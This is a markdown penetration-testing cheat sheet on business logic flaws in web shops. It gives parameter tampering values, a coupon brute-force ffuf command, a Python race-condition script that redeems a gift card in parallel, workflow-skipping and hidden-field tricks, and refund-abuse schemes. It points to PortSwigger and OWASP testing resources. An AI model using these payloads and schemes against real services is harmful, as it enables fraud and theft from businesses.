# 💼 Business Logic Flaws

## Overview

Business logic flaws are weaknesses in the design and implementation of an application that allow attackers to misuse legitimate functionality in ways not intended by developers. These are often missed by automated scanners.

---

## Price / Currency Manipulation

```
# Set item price to 0
price=0

# Set quantity to negative (negative discount)
quantity=-1

# Set price to negative (credit to account)
price=-100.00

# Integer overflow
quantity=99999999999

# Floating point tricks
price=9.99999999999999

# Currency symbol manipulation
$10  →  try sending 10 in another currency field
```

---

## Order of Operations Bypass (Workflow Abuse)

Many apps enforce a checkout flow: cart → shipping → payment → confirm.

```
# Skip payment step
1. Add item to cart  →  /cart/add
2. Go directly to:   →  /order/confirm?cart_id=XYZ
# App may confirm order without checking payment
```

Similarly, test skipping email verification steps, 2FA prompts, etc.

---

## Coupon / Promo Code Abuse

```
# Apply same coupon multiple times
POST /apply-coupon  (send same code 5x via race condition)

# Reuse a single-use coupon after deletion
# Stack multiple coupons together
# Negative discounts
amount=-50

# Brute-force coupon codes
ffuf -u "https://target.com/apply?code=FUZZ" -w coupon_wordlist.txt
```

---

## Race Conditions

```bash
# Two simultaneous requests to spend/transfer funds
# Use Burp Turbo Intruder or send parallel requests

# Example: redeeming a gift card twice
import threading, requests

def redeem():
    requests.post("https://target.com/redeem", 
                  data={"code": "GIFT50", "uid": "123"},
                  cookies={"session": "YOUR_TOKEN"})

threads = [threading.Thread(target=redeem) for _ in range(10)]
for t in threads: t.start()
for t in threads: t.join()
```

Burp Suite → Repeater → Right click → "Send to Turbo Intruder" for parallel sends.

---

## Account / Privilege Escalation via Logic

```
# Register with admin email domain attempt
email=attacker@target.com

# Case sensitivity in email
Admin@target.com vs admin@target.com

# Password reset linkage
# Reset victim's password by providing their email to YOUR session flow

# Account merging logic abuse
# Create account with victim's email, then trigger "merge social login"
```

---

## Inconsistent Validation

```
# Backend validates, frontend doesn't — intercept and modify POST
# Example: only frontend validates file size
# Upload 100MB file directly via Burp, bypass size check

# Hidden field manipulation
<input type="hidden" name="role" value="user">
# Intercept and change to admin
```

---

## Time-Based Logic Attacks

```
# Discount expires at midnight — send request at 23:59:59.999
# Trial period expires — manipulate Date header if trusted
Date: 2020-01-01 00:00:00
```

---

## Refund / Return Abuse

```
# Buy item → request refund → keep item (delivery confirmation bypass)
# Buy with gift card → refund to credit card (convert gift card to cash)
# Refund order that used store credit to get real money back
```

---

## Checklist

- [ ] Test all numeric fields with 0, negative, and huge values
- [ ] Try skipping steps in multi-step workflows
- [ ] Apply promo codes multiple times via race condition
- [ ] Try the same gift card / coupon redemption in parallel
- [ ] Check for hidden form fields and tamper them
- [ ] Test logic around free trials and paid features
- [ ] Test refund and return flows edge cases
- [ ] Look for off-by-one errors in counters/limits

---

## References

- [PortSwigger Business Logic Labs](https://portswigger.net/web-security/logic-flaws)
- [OWASP Testing for Business Logic](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/10-Business_Logic_Testing/)
- [HackTricks - Business Logic](https://book.hacktricks.xyz/pentesting-web/business-logic-vulnerabilities)
